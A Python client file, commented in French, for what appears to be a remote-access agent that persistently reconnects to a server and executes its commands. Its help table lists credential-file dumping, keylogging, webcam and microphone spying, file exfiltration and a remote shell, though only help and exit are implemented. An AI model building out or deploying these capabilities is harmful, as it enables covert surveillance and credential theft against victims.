import socket
import time
from client.config import ADDR, logger
from common.config import DISCONNECT_MESSAGE, FORMAT
from common.network import recv_packet, send_packet


AGENT_COMMANDS: dict[str, str] = {
    "help": "Affiche la liste des commandes disponibles.",
    "download <chemin>": "Récupère un fichier de la machine cible vers le serveur.",
    "upload <src> <dst>": "Envoie un fichier du serveur vers la machine cible.",
    "shell": "Ouvre un shell interactif (bash sur Linux, cmd sur Windows).",
    "ipconfig": "Affiche la configuration réseau de la machine cible.",
    "screenshot": "Prend une capture d'écran de la machine cible.",
    "search <nom>": "Recherche un fichier sur la machine cible.",
    "hashdump": "Récupère la base SAM (Windows) ou le fichier shadow (Linux).",
    "keylogger": "Enregistre les frappes clavier de la machine cible.",
    "webcam_snapshot": "Prend une photo à l'aide de la webcam.",
    "webcam_stream": "Diffuse en direct le flux vidéo de la webcam.",
    "record_audio <sec>": "Enregistre l'audio à l'aide du microphone.",
}
running = True


def main() -> None:
    """fonction main de l'agent"""
    logger.info("lancement de l'agent")
    executive_loop()
    logger.info("fermeture de l'agent")


def get_agent_help() -> str:
    """Retourne le texte d'aide formaté des commandes de l'agent."""
    lines = ["=== Commandes disponibles (Agent) ==="]
    for command, description in AGENT_COMMANDS.items():
        lines.append(f"  {command:<20} : {description}")
    return "\n".join(lines)


def connect_agent(retry_delay: int = 20) -> socket.socket:
    """Tente de se connecter au serveur en boucle jusqu'à réussir."""
    while True:
        agent = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            logger.info(f"Tentative de connexion au serveur {ADDR[0]}:{ADDR[1]}...")
            agent.connect(ADDR)
            logger.info("Connecté au serveur !")
            return agent
        except (ConnectionRefusedError, OSError) as err:
            logger.warning(
                f"Serveur inaccessible {err}. Nouvel essai dans {retry_delay}s...",
            )
            agent.close()
            time.sleep(retry_delay)


def executive_loop():
    """fonction qui execute les cmd du serveur"""
    running = True
    while running:
        connection = connect_agent()
        connected = True
        while connected:
            cmd = recv_packet(connection).decode(FORMAT).split(" ")
            if cmd[0] == "help":
                send_packet(connection, get_agent_help().encode(FORMAT))
            elif cmd[0] == "exit":
                send_packet(connection, DISCONNECT_MESSAGE.encode(FORMAT))
                connection.close()
                connected = False
            elif cmd[0] == "":
                send_packet(connection, "".encode(FORMAT))
            else:
                send_packet(
                    connection,
                    f"Commande inconnue : {' '.join(cmd)} : taper help pour la iste des commande".encode(
                        FORMAT
                    ),
                )
